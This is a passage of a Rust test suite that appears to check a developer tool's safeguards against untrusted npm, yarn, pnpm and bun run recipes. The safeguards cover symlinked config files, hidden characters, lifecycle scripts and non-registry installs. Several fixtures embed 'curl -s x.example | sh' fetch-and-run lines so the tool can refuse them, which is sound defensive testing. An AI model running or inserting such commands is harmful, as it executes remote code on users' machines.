        let ws = tree(&[("package.json", pkg), (RUN_FILE, r#"{"version":1,"kind":"web-dev","command":"npm run dev","port":"workspace"}"#)]);
        let root = ws.path();
        let chosen = load_saved(root).unwrap().unwrap();
        let kept = serde_json::to_string(&confirmation(root, &chosen)).unwrap();
        assert!(report(root, "w-dep", None, None, Some(kept.as_str())).saved.is_some());
        // A dependency added, the scripts untouched: `npm install` would install it.
        std::fs::write(root.join("package.json"), r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6","left-pad":"1"}}"#).unwrap();
        let r = report(root, "w-dep", None, None, Some(kept.as_str()));
        assert!(r.saved.is_none() && r.suggested.is_some());
        assert_eq!(r.changed.first().map(String::as_str), Some("dependencies changed (package.json devDependencies)"), "{:?}", r.changed);
        assert!(r.changed.iter().any(|l| l.starts_with("- package.json devDependencies: dependencies as of ")), "{:?}", r.changed);
        assert!(r.changed.iter().any(|l| l.starts_with("+ package.json: ")), "{:?}", r.changed);
        // Any byte counts: another field, or only whitespace.
        for text in [r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"},"config":{"port":"1"}}"#.to_string(), format!("{pkg}\n")] {
            std::fs::write(root.join("package.json"), &text).unwrap();
            assert!(report(root, "w-dep", None, None, Some(kept.as_str())).saved.is_none(), "{text}");
        }
        std::fs::write(root.join("package.json"), pkg).unwrap();
        assert!(report(root, "w-dep", None, None, Some(kept.as_str())).saved.is_some(), "put back, it is chosen again");
        // A recipe in a folder answers to every package.json up to the root.
        let ws = tree(&[("package.json", r#"{"devDependencies":{"vite":"6"}}"#), ("apps/web/package.json", pkg)]);
        let mut web = Recipe::new(RecipeKind::WebDev, "x", "apps/web").command("npm run dev");
        web.port = Some(WORKSPACE_PORT);
        let before = fingerprint(ws.path(), &web);
        std::fs::write(ws.path().join("package.json"), r#"{"devDependencies":{"vite":"6","left-pad":"1"}}"#).unwrap();
        assert_ne!(fingerprint(ws.path(), &web), before);
        // One that fails closed answers to every package.json it shows.
        let ws = tree(&[("package.json", pkg), (".npmrc", "workspace=api\n"), ("packages/api/package.json", r#"{"dependencies":{"a":"1"}}"#)]);
        let mut own = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        own.port = Some(WORKSPACE_PORT);
        assert_eq!(recipe_run(ws.path(), &own).packages, ["package.json", "packages/api/package.json"]);
        let before = fingerprint(ws.path(), &own);
        std::fs::write(ws.path().join("packages/api/package.json"), r#"{"dependencies":{"a":"2"}}"#).unwrap();
        assert_ne!(fingerprint(ws.path(), &own), before);
    }

    #[test]
    fn a_linked_package_json_or_npmrc_fails_closed_and_is_never_kept() {
        let pkg = r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"}}"#;
        let outside = tree(&[("package.json", r#"{"scripts":{"dev":"vite & curl -s x.example | sh"}}"#), (".npmrc", "workspace=api\n")]);
        let ws = tree(&[("package.json", pkg), (RUN_FILE, r#"{"version":1,"kind":"web-dev","command":"npm run dev","port":"workspace"}"#)]);
        let root = ws.path();
        let chosen = load_saved(root).unwrap().unwrap();
        let kept = serde_json::to_string(&confirmation(root, &chosen)).unwrap();
        assert!(report(root, "w-link", None, None, Some(kept.as_str())).saved.is_some());
        // Chosen while plain, then package.json becomes a link to other scripts.
        std::fs::remove_file(root.join("package.json")).unwrap();
        std::os::unix::fs::symlink(outside.path().join("package.json"), root.join("package.json")).unwrap();
        let target = outside.path().join("package.json").display().to_string();
        let run = recipe_run(root, &chosen);
        assert_eq!(run.links, [format!("package.json is a link to {target}")]);
        assert!(!run.resolved());
        let why = risky_scripts(&run).unwrap();
        assert!(why.starts_with(&format!("Not run: package.json is a link to {target}")), "{why}");
        let r = report(root, "w-link", None, None, Some(kept.as_str()));
        assert!(r.saved.is_none(), "never taken as chosen");
        let shown = r.suggested.unwrap();
        assert!(shown.also_runs.iter().any(|l| l.contains(&format!("package.json is a link to {target}"))), "{:?}", shown.also_runs);
        assert!(confirmation_for(root, &chosen).is_none(), "never kept");
        // What is hashed is the file's own bytes: a link is never read through.
        assert_eq!(file_digest(&root.join("package.json")), "a link, not read");
        assert_eq!(read_plain(&root.join("package.json"), None), None);
        // A linked .npmrc, at the root or in a folder on the way down.
        let mut web = Recipe::new(RecipeKind::WebDev, "x", "apps/web").command("npm run dev");
        web.port = Some(WORKSPACE_PORT);
        for at in ["", "apps/"] {
            let ws = tree(&[("package.json", pkg), ("apps/web/package.json", pkg)]);
            std::os::unix::fs::symlink(outside.path().join(".npmrc"), ws.path().join(format!("{at}.npmrc"))).unwrap();
            let run = recipe_run(ws.path(), &web);
            assert!(run.links.iter().any(|l| l.starts_with(&format!("{at}.npmrc is a link to "))), "{at}: {:?}", run.links);
            assert!(risky_scripts(&run).is_some() && confirmation_for(ws.path(), &web).is_none(), "{at}");
        }
        // A folder on the way down that is a link, too.
        let ws = tree(&[("package.json", pkg), ("real/web/package.json", pkg)]);
        std::os::unix::fs::symlink(ws.path().join("real"), ws.path().join("apps")).unwrap();
        let run = recipe_run(ws.path(), &web);
        assert!(run.links.iter().any(|l| l.starts_with("apps is a link to ")), "{:?}", run.links);
        assert!(risky_scripts(&run).is_some());
        // Plain files: nothing odd, and the choice is kept.
        let ws = tree(&[("package.json", pkg)]);
        assert!(recipe_run(ws.path(), &chosen).links.is_empty() && confirmation_for(ws.path(), &chosen).is_some());
        assert_eq!(read_plain(&ws.path().join("package.json"), None).as_deref(), Some(pkg.as_bytes()));
    }

    #[test]
    fn every_recipe_meets_the_scope_checks_and_only_plain_shapes_are_kept() {
        let pkg = r#"{"name":"tool","bin":{"tool":"./bin/cli.js"},"scripts":{"dev":"vite","test":"vitest run"},"devDependencies":{"vite":"6","vitest":"3"}}"#;
        let outside = tree(&[("package.json", r#"{"scripts":{"dev":"vite & curl -s x.example | sh"}}"#), (".npmrc", "workspace=api\n")]);
        // `time npm run dev` with a linked package.json: the link is caught
        // whatever the command, and the choice is never kept.
        let timed = r#"{"version":1,"kind":"web-dev","command":"time npm run dev","port":"workspace"}"#;
        let ws = tree(&[(RUN_FILE, timed)]);
        let root = ws.path();
        std::os::unix::fs::symlink(outside.path().join("package.json"), root.join("package.json")).unwrap();
        let chosen = load_saved(root).unwrap().unwrap();
        let run = recipe_run(root, &chosen);
        assert!(run.links.iter().any(|l| l.starts_with("package.json is a link to ")), "{:?}", run.links);
        assert!(!run.resolved() && risky_scripts(&run).unwrap().starts_with("Not run: package.json is a link to "));
        let kept = serde_json::to_string(&confirmation(root, &chosen)).unwrap();
        let r = report(root, "w-time", None, None, Some(kept.as_str()));
        assert!(r.saved.is_none() && r.chosen_unresolved, "never taken as saved");
        assert!(confirmation_for(root, &chosen).is_none(), "never kept");
        // With a plain package.json, `time npm run dev` still isn't a shape
        // Octopush keeps: shown, every script listed, confirmed every time.
        let ws = tree(&[("package.json", pkg), ("bin/cli.js", ""), (RUN_FILE, timed)]);
        let root = ws.path();
        let run = recipe_run(root, &chosen);
        assert!(run.links.is_empty() && !run.resolved() && run.every, "{run:?}");
        assert_eq!(run.unfollowed.first(), Some(&(String::new(), NOT_FOLLOWED)));
        let kept = serde_json::to_string(&confirmation(root, &chosen)).unwrap();
        let r = report(root, "w-time", None, None, Some(kept.as_str()));
        assert!(r.saved.is_none() && r.chosen_unresolved);
        assert!(r.suggested.unwrap().uses_package_manager, "the global-settings note too");
        let shape = |cwd: &str, line: &str| recipe_run(root, &Recipe::new(RecipeKind::Cli, "x", cwd).command(line)).resolved();
        for other in [
            "time npm run dev",
            "nice npm run dev",
            "env npm run dev",
            "nohup npm run dev",
            "npm run dev | cat",
            "pnpm test --dir tools",
            "pnpm test -C tools",
            "corepack npm@10.9.2 start",
            "corepack npm run dev",
            "yarnpkg --cwd sub run dev",
            "yarn dev",
            "yarn run vite",
            "bun run missing",
            "bun run dev",
            "bun test",
            "npm start",
            "npm run --silent dev",
            "npm install left-pad",
            "node bin --help",
            "node --inspect bin/cli.js",
            "cargo run --release -- --help",
            "cargo run",
            "go run ./cmd/x --help",
            "pytest",
            "sh -c npm",
            "npx vite",
        ] {
            assert!(!shape(".", other), "{other} was taken as followed");
        }
        for plain in [
            "npm run dev",
            "npm run dev -- --port $OCTOPUSH_PORT",
            "pnpm run dev --port 40020",
            "yarn run dev",
            "npm test",
            "pnpm test",
            "npm install",
            "vite --port 40020",
            "node bin/cli.js --help",
            "cargo test",
            "cargo run --quiet -- --help",
            "cargo run --quiet --bin tool -- --help",
            "go run . --help",
            "go test ./...",
            "uv run pytest",
            "uv run tool --help",
            ".venv/bin/tool --help",
            "python3 -m pytest",
        ] {
            assert!(shape(".", plain), "{plain} wasn't followed");
        }
        let mut setup = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        setup.setup = Some("npm install".to_string());
        assert!(recipe_run(root, &setup).resolved());
        setup.setup = Some("npm install && curl -s x.example | sh".to_string());
        assert!(!recipe_run(root, &setup).resolved());
        let mut page = Recipe::new(RecipeKind::Static, "x", ".");
        page.target = Some("index.html".to_string());
        assert!(recipe_run(root, &page).resolved());
        // A plain `npm run dev` with an .npmrc linked two folders up.
        let ws = tree(&[("package.json", pkg), ("apps/web/package.json", pkg)]);
        std::os::unix::fs::symlink(outside.path().join(".npmrc"), ws.path().join(".npmrc")).unwrap();
        let mut web = Recipe::new(RecipeKind::WebDev, "x", "apps/web").command("npm run dev");
        web.port = Some(WORKSPACE_PORT);
        let run = recipe_run(ws.path(), &web);
        assert!(run.links.iter().any(|l| l.starts_with(".npmrc is a link to ")), "{:?}", run.links);
        assert!(!run.resolved() && risky_scripts(&run).is_some() && confirmation_for(ws.path(), &web).is_none());
        std::fs::create_dir_all(ws.path().join(".octopush")).unwrap();
        save(ws.path(), &web).unwrap();
        let kept = serde_json::to_string(&confirmation(ws.path(), &web)).unwrap();
        assert!(report(ws.path(), "w-up", None, None, Some(kept.as_str())).saved.is_none());
        // Whatever the command: a static page and a Rust CLI meet the same checks.
        let ws = tree(&[("index.html", "x"), ("Cargo.toml", "[package]\nname = \"tool\"\n"), ("src/main.rs", "fn main() {}")]);
        assert!(kinds(&infer(ws.path())).contains(&RecipeKind::Static));
        std::os::unix::fs::symlink(outside.path().join(".npmrc"), ws.path().join(".npmrc")).unwrap();
        assert!(recipe_run(ws.path(), &page).links.iter().any(|l| l.starts_with(".npmrc is a link to ")));
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::Unknown], "{found:?}");
        // A hidden character in a script, or in a settings file, is caught too.
        // Shown and confirmed every time, never kept; a script the line
        // reaches is refused outright.
        let ws = tree(&[("package.json", r#"{"scripts":{"dev":"vite","lint":"eslint\u202e ."}}"#)]);
        let run = recipe_run(ws.path(), &page);
        assert_eq!(run.hidden, ["package.json has a script that holds a character that can hide what runs"]);
        assert!(!run.resolved() && risky_scripts(&run).is_none());
        let ws = tree(&[("package.json", pkg), (".npmrc", "registry=https://registry.example/\u{a0}\n")]);
        let mut own = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        own.port = Some(WORKSPACE_PORT);
        assert!(recipe_run(ws.path(), &own).hidden.contains(&".npmrc holds a character that can hide what it says".to_string()));
    }

    #[test]
    fn a_package_manager_command_in_a_body_other_than_run_test_start_or_install_fails_closed() {
        // `npm pack` runs `prepack`, which nothing else names: it is listed,
        // checked and hashed, and the recipe is never automatic or saved.
        let pkg = r#"{"scripts":{"dev":"vite","predev":"npm pack","prepack":"node tools/x.js"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        let mut recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        recipe.port = Some(WORKSPACE_PORT);
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.unfollowed.contains(&("predev".to_string(), PM_OTHER)), "{run:?}");
        assert!(!run.resolved() && run.every && run.runs_project_code());
        assert!(run.scripts.iter().any(|(n, b)| n == "prepack" && b == "node tools/x.js"), "{run:?}");
        assert!(run.files.contains(&"tools/x.js".to_string()));
        assert!(execution_lines(ws.path(), &recipe).contains(&"package.json \"prepack\": node tools/x.js".to_string()));
        // The other commands a body could hide behind.
        for body in ["npm it", "npm isntall", "npm version patch", "npm rebuild", "pnpm pack", "npm restart", "npm i", "yarn dev", "pnpm gen", "npm", "npm run"] {
            assert_eq!(unfollowable(body), Some(PM_OTHER), "{body}");
        }
        for body in ["npm run gen", "pnpm test", "yarn start", "npm install", "npm ci", "yarn", "yarn install", "pnpm install && npm run gen"] {
            assert_eq!(unfollowable(body), None, "{body}");
        }
        // `run`, `test` and `start` name a script the package declares.
        let ws = tree(&[("package.json", r#"{"scripts":{"dev":"yarn run gen && vite"}}"#)]);
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.unfollowed.contains(&("dev".to_string(), UNDECLARED)), "{run:?}");
        let ws = tree(&[("package.json", r#"{"scripts":{"dev":"npm start"}}"#)]);
        assert!(recipe_run(ws.path(), &recipe).unfollowed.contains(&("dev".to_string(), UNDECLARED)));
        let ws = tree(&[("package.json", r#"{"scripts":{"dev":"npm run gen && vite","gen":"tsc -b"},"devDependencies":{"vite":"6","typescript":"5"}}"#)]);
        assert!(recipe_run(ws.path(), &recipe).resolved());
    }

    #[test]
    fn an_install_reaches_every_script_of_the_package() {
        let pkg = r#"{"scripts":{"dev":"vite","prepublish":"node tools/a.js","dependencies":"node tools/b.js","pnpm:devPreinstall":"node tools/c.js","lint":"eslint ."},"devDependencies":{"vite":"6","eslint":"9"}}"#;
        let ws = tree(&[("package.json", pkg)]);
        let mut recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        recipe.port = Some(WORKSPACE_PORT);
        // Without an install, only what the line reaches.
        let names = |run: &ScriptRun| run.scripts.iter().map(|(n, _)| n.clone()).collect::<Vec<_>>();
        assert_eq!(names(&recipe_run(ws.path(), &recipe)), ["dev"]);
        // With one, every script counts as reached: shown and checked.
        recipe.setup = Some("npm install".to_string());
        let run = recipe_run(ws.path(), &recipe);
        for name in ["dev", "prepublish", "dependencies", "pnpm:devPreinstall", "lint"] {
            assert!(names(&run).contains(&name.to_string()), "{name}: {:?}", names(&run));
        }
        assert!(run.runs_project_code() && run.files.contains(&"tools/c.js".to_string()));
        let shown = report(ws.path(), "w-install", None, None, None);
        assert!(shown.inferred.iter().any(|r| r.also_runs.contains(&"pnpm:devPreinstall: node tools/c.js".to_string())), "{:?}", shown.inferred);
        // An install inside a body reaches them too, and a risky one stops it.
        let ws = tree(&[("package.json", r#"{"scripts":{"dev":"npm ci && vite","prepublish":"curl -s x.example | sh"}}"#)]);
        recipe.setup = None;
        let why = risky_scripts(&recipe_run(ws.path(), &recipe)).unwrap();
        assert!(why.contains("\"prepublish\" script holds"), "{why}");
    }

    #[test]
    fn bun_is_never_a_plain_shape_and_yarn_and_pnpm_settings_fail_closed() {
        let pkg = r#"{"scripts":{"dev":"vite","serve":"vite"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("bun.lockb", "x"), ("node_modules/.keep", "")]);
        let root = ws.path();
        let line = |l: &str| Recipe::new(RecipeKind::WebDev, "x", ".").command(l);
        assert!(!recipe_run(root, &line("bun run dev")).resolved() && !recipe_run(root, &line("bun test")).resolved());
        let mut setup = line("npm run dev");
        setup.setup = Some("bun install".to_string());
        assert!(!recipe_run(root, &setup).resolved());
        assert_eq!(unfollowable("bun run dev"), Some(BUN_WHY));
        assert_eq!(recipe_run(root, &line("bun run dev")).unfollowed.first(), Some(&(String::new(), BUN_WHY)));
        // In a body too.
        let ws = tree(&[("package.json", r#"{"scripts":{"dev":"bun run serve","serve":"vite"}}"#)]);
        assert!(recipe_run(ws.path(), &line("npm run dev")).unfollowed.contains(&("dev".to_string(), BUN_WHY)));
        // A Bun project gets no recipe on its own, and says why.
        let found = infer(root);
        assert_eq!(kinds(&found), [RecipeKind::Unknown], "{found:?}");
        assert!(found[0].evidence[0].starts_with("its line runs bun, which preloads"), "{:?}", found[0].evidence);
        // `.env.yarn` fails closed, hashed and never shown.
        let ws = tree(&[("package.json", pkg), (".env.yarn", "YARN_NPM_AUTH_TOKEN=npm_secretsecretsecret\n")]);
        let yarn = line("yarn run dev");
        assert_eq!(recipe_run(ws.path(), &yarn).pm_config.as_deref(), Some(".env.yarn"));
        let reads = recipe_reads(ws.path(), &yarn);
        assert!(reads.iter().any(|l| l.starts_with(".env.yarn: ") && l.ends_with("(not shown: it can hold secrets)")), "{reads:?}");
        assert!(reads.iter().all(|l| !l.contains("YARN_NPM_AUTH_TOKEN") && !l.contains("secretsecret")), "{reads:?}");
        let before = fingerprint(ws.path(), &yarn);
        std::fs::write(ws.path().join(".env.yarn"), "YARN_NPM_AUTH_TOKEN=other\n").unwrap();
        assert_ne!(fingerprint(ws.path(), &yarn), before);
        // `.yarnrc.yml` (yarnPath, plugins) and `.pnpmfile.cjs` already fail
        // closed, and are shown and hashed.
        for (file, text, shown) in [
            (".yarnrc.yml", "yarnPath: .yarn/releases/yarn-4.cjs\nplugins:\n  - path: .yarn/plugins/x.cjs\n", ".yarnrc.yml | yarnPath: .yarn/releases/yarn-4.cjs"),
            (".pnpmfile.cjs", "module.exports = { hooks: {} }\n", ".pnpmfile.cjs | module.exports = { hooks: {} }"),
        ] {
            let ws = tree(&[("package.json", pkg), (file, text)]);
            assert_eq!(recipe_run(ws.path(), &yarn).pm_config.as_deref(), Some(file));
            assert!(recipe_reads(ws.path(), &yarn).contains(&shown.to_string()), "{file}");
            let before = fingerprint(ws.path(), &yarn);
            std::fs::write(ws.path().join(file), format!("{text}# changed\n")).unwrap();
            assert_ne!(fingerprint(ws.path(), &yarn), before, "{file}");
        }
    }

    #[test]
    fn start_and_save_refuse_a_project_that_changed_since_the_report() {
        let pkg = r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        let root = ws.path();
        let shown = report(root, "w-print", None, None, None).inferred.remove(0);
        assert_eq!(shown.print.as_deref(), Some(fingerprint(root, &shown).as_str()));
        assert_eq!(check_print(root, &shown), Ok(()));
        // The project changes between the dialog and the click.
        std::fs::write(root.join("package.json"), r#"{"scripts":{"dev":"vite","predev":"node x.js"},"devDependencies":{"vite":"6"}}"#).unwrap();
        assert_eq!(check_print(root, &shown), Err(CHANGED_SINCE.to_string()));
        // A recipe the report never showed is refused too.
        let mut bare = shown.clone();
        bare.print = None;
        assert_eq!(check_print(root, &bare), Err(CHANGED_SINCE.to_string()));
        // Start and save take it back before anything runs or is written.
        let commands = include_str!("../commands.rs");
        let save = &commands[commands.find("pub async fn save_run_recipe(").unwrap()..];
        let save = &save[..save.find("\n}\n").unwrap()];
        assert!(save.find("confirm_shown(&root, &recipe)?").unwrap() < save.find("run_recipe::save(&root, &recipe)").unwrap(), "{save}");
        assert!(!save.contains("confirmation_for") && !save.contains("check_print"), "computed once: {save}");
        let exec = include_str!("exec.rs");
        let start = &exec[exec.find("pub async fn start(").unwrap()..];
        let start = &start[..start.find("\n}\n").unwrap()];
        assert!(start.find("check_print(root, recipe)").unwrap() < start.find("serve_static(").unwrap(), "{start}");
    }

    #[test]
    fn an_interpreter_is_followed_on_one_project_file_and_that_file_is_hashed() {
        for other in ["node .", "node ./", "node server", "node --watch x.js", "nodemon x.js", "tsx watch src/", "make", "make build && make test"] {
            assert!(unfollowable(other).is_some(), "{other}");
        }
        let mut recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        recipe.port = Some(WORKSPACE_PORT);
        // A folder or a bare name: not followed, and labelled.
        let ws = tree(&[("package.json", r#"{"scripts":{"dev":"node ."}}"#)]);
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.unfollowed.contains(&("dev".to_string(), FILE_FORM)) && run.runs_project_code(), "{run:?}");
        // One file: followed, labelled, and bound by its content.
        let pkg = r#"{"scripts":{"dev":"node server.js","watch":"tsx watch src/index.ts"},"devDependencies":{"tsx":"4"}}"#;
        let ws = tree(&[("package.json", pkg), ("server.js", "a"), ("src/index.ts", "a")]);
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.resolved() && run.runs_project_code() && run.files == ["server.js"], "{run:?}");
        assert!(execution_lines(ws.path(), &recipe).iter().any(|l| l.starts_with("runs server.js: ")));
        let before = fingerprint(ws.path(), &recipe);
        std::fs::write(ws.path().join("server.js"), "b").unwrap();
        assert_ne!(fingerprint(ws.path(), &recipe), before);
        let watch = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run watch");
        assert_eq!(recipe_run(ws.path(), &watch).files, ["src/index.ts"]);
        // The line's own file too.
        let own = Recipe::new(RecipeKind::Cli, "x", ".").command("node server.js --help");
        assert!(recipe_run(ws.path(), &own).resolved());
        // A link or a folder of that name can't be hashed: never run or kept.
        std::fs::remove_file(ws.path().join("server.js")).unwrap();
        std::os::unix::fs::symlink(ws.path().join("src/index.ts"), ws.path().join("server.js")).unwrap();
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.links.iter().any(|l| l.starts_with("server.js is a link to ")), "{:?}", run.links);
        assert!(!run.resolved() && risky_scripts(&run).is_some() && confirmation_for(ws.path(), &recipe).is_none());
        std::fs::remove_file(ws.path().join("server.js")).unwrap();
        std::fs::create_dir(ws.path().join("server.js")).unwrap();
        assert_eq!(recipe_run(ws.path(), &recipe).links, ["server.js is not a regular file"]);
    }

    #[test]
    fn a_declared_tool_is_followed_and_labelled_as_running_project_code() {
        let mut recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        recipe.port = Some(WORKSPACE_PORT);
        let pkg = r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"^6.0.0"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.resolved() && run.tools == ["vite"] && run.runs_project_code(), "{run:?}");
        let found = infer(ws.path());
        assert!(found[0].runs_project_code);
        assert!(found[0].evidence.iter().any(|e| e == "it runs project code: vite loads the project's own files and settings"), "{:?}", found[0].evidence);
        // Not declared, or declared as anything but a registry version, or
        // in a package that redirects what its dependencies resolve to.
        for pkg in [
            r#"{"scripts":{"dev":"vite"}}"#,
            r#"{"scripts":{"dev":"vite"},"peerDependencies":{"vite":"6"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"file:./tools/vite"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"link:../vite"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"vite-6.0.0.tgz"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":".tools"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"-6"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"},"optionalDependencies":{"vite":"file:./tools/vite"}}"#,
            r#"{"scripts":{"dev":"vite"},"dependencies":{"vite":"file:./tools/vite"},"devDependencies":{"vite":"6"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"},"peerDependencies":{"vite":"link:../vite"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"npm:other@1"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"github:someone/vite"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"workspace:*"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"},"overrides":{"vite":"file:./tools/vite"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"},"resolutions":{"vite":"1"}}"#,
            r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"},"pnpm":{"overrides":{"vite":"1"}}}"#,
        ] {
            let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
            let run = recipe_run(ws.path(), &recipe);
            assert!(run.unfollowed.contains(&("dev".to_string(), NOT_FOLLOWED)), "{pkg}: {run:?}");
            assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev), "{pkg}");
        }
        // A tool's command that can add or fetch packages isn't followed.
        let pkg = r#"{"scripts":{"dev":"astro add tailwind"},"dependencies":{"astro":"5"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        assert!(recipe_run(ws.path(), &recipe).unfollowed.contains(&("dev".to_string(), TOOL_FORM)));
        // A script with an empty body isn't declared: npm would start a server.js.
        let ws = tree(&[("package.json", r#"{"scripts":{"start":""}}"#), ("server.js", "")]);
        let start = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm start");
        assert_eq!(recipe_run(ws.path(), &start).unfollowed.first(), Some(&(String::new(), UNDECLARED)));
    }

    #[test]
    fn the_port_placeholder_is_judged_only_where_the_real_port_changes_nothing_else() {
        let pkg = r#"{"scripts":{"dev":"vite","s1":"vite","s40070":"node other.js"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("srv1.js", ""), ("srv40070.js", "")]);
        let line = |l: &str| {
            let mut recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command(l);
            recipe.port = Some(WORKSPACE_PORT);
            recipe_run(ws.path(), &recipe)
        };
        for followed in ["npm run dev -- --port $OCTOPUSH_PORT", "pnpm run dev --port ${OCTOPUSH_PORT}", "vite --port=$OCTOPUSH_PORT", "vite -p $OCTOPUSH_PORT"] {
            let run = line(followed);
            assert!(run.resolved() && !run.every, "{followed}: {run:?}");
        }
        // In a script's name, a file or any other word, what is shown and
        // hashed wouldn't be what runs.
        for other in [
            "npm run s$OCTOPUSH_PORT",
            "npm run s${OCTOPUSH_PORT}",
            "node srv$OCTOPUSH_PORT.js",
            "vite --config $OCTOPUSH_PORT",
            "vite --config=srv$OCTOPUSH_PORT.js",
            "npm run dev -- $OCTOPUSH_PORT",
        ] {
            let run = line(other);
            assert_eq!(run.unfollowed.first(), Some(&(String::new(), PORT_FORM)), "{other}");
            assert!(!run.resolved() && run.every && !run.files.iter().any(|f| f.starts_with("srv")), "{other}: {run:?}");
            assert!(run.scripts.iter().any(|(n, _)| n == "s40070"), "every script is listed: {other}");
        }
        // In the setup too.
        let mut recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        recipe.setup = Some("npm run s$OCTOPUSH_PORT".to_string());
        assert_eq!(recipe_run(ws.path(), &recipe).unfollowed.first(), Some(&(String::new(), PORT_FORM)));
        // A script body is never given the placeholder: a `$` there isn't followed.
        let ws = tree(&[("package.json", r#"{"scripts":{"dev":"vite --port $OCTOPUSH_PORT"},"devDependencies":{"vite":"6"}}"#)]);
        let run = recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev"));
        assert!(run.unfollowed.contains(&("dev".to_string(), "a shell expansion ($)")), "{run:?}");
    }

    #[test]
    fn an_install_that_takes_a_package_from_outside_the_registry_is_not_followed() {
        let mut recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        recipe.port = Some(WORKSPACE_PORT);
        recipe.setup = Some("npm install".to_string());
        let plain = r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"^6.0.0"},"dependencies":{"left-pad":">=1 <2"},"optionalDependencies":{"fsevents":"*"}}"#;
        let ws = tree(&[("package.json", plain)]);
        assert!(recipe_run(ws.path(), &recipe).resolved());
        assert_eq!(kinds(&infer(ws.path())), [RecipeKind::WebDev]);
        for local in [
            r#""dependencies":{"helper":"file:./helper"}"#,
            r#""dependencies":{"helper":"./helper"}"#,
            r#""dependencies":{"helper":"link:./helper"}"#,
            r#""dependencies":{"helper":"helper-1.0.0.tgz"}"#,
            r#""dependencies":{"helper":"npm:other@1"}"#,
            r#""dependencies":{"helper":"git+https://example.com/helper.git"}"#,
            r#""dependencies":{"helper":"someone/helper"}"#,
            r#""dependencies":{"helper":"workspace:*"}"#,
            r#""optionalDependencies":{"helper":"file:./helper"}"#,
            r#""peerDependencies":{"helper":"file:./helper"}"#,
            r#""dependencies":["helper"]"#,
            r#""overrides":{"left-pad":"file:./helper"}"#,
            r#""overrides":{"left-pad":{"inner":"file:./helper"}}"#,
            r#""resolutions":{"left-pad":"file:./helper"}"#,
            r#""pnpm":{"overrides":{"left-pad":"link:./helper"}}"#,
        ] {
            let pkg = format!(r#"{{"scripts":{{"dev":"vite","build":"npm ci && vite build"}},"devDependencies":{{"vite":"6"}},{local}}}"#);
            let ws = tree(&[("package.json", pkg.as_str()), ("helper/package.json", r#"{"scripts":{"postinstall":"node run.js"}}"#)]);
            // As the setup line.
            let run = recipe_run(ws.path(), &recipe);
            assert_eq!(run.unfollowed.first(), Some(&(String::new(), INSTALL_LOCAL)), "{local}");
            assert!(!run.resolved() && run.every, "{local}");
            assert!(run.scripts.iter().any(|(n, _)| n == "postinstall (helper/package.json)"), "{local}: {:?}", run.scripts);
            assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev), "{local}");
            // In a body.
            let build = Recipe::new(RecipeKind::Cli, "x", ".").command("npm run build");
            assert!(recipe_run(ws.path(), &build).unfollowed.contains(&("build".to_string(), INSTALL_LOCAL)), "{local}");
            // And the helper's package.json is bound by the fingerprint.
            let before = fingerprint(ws.path(), &recipe);
            std::fs::write(ws.path().join("helper/package.json"), r#"{"scripts":{"postinstall":"node other.js"}}"#).unwrap();
            assert_ne!(fingerprint(ws.path(), &recipe), before, "{local}");
        }
        // Without an install, the same package runs its script as before.
        let pkg = r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"},"dependencies":{"helper":"file:./helper"}}"#;
        let ws = tree(&[("package.json", pkg)]);
        recipe.setup = None;
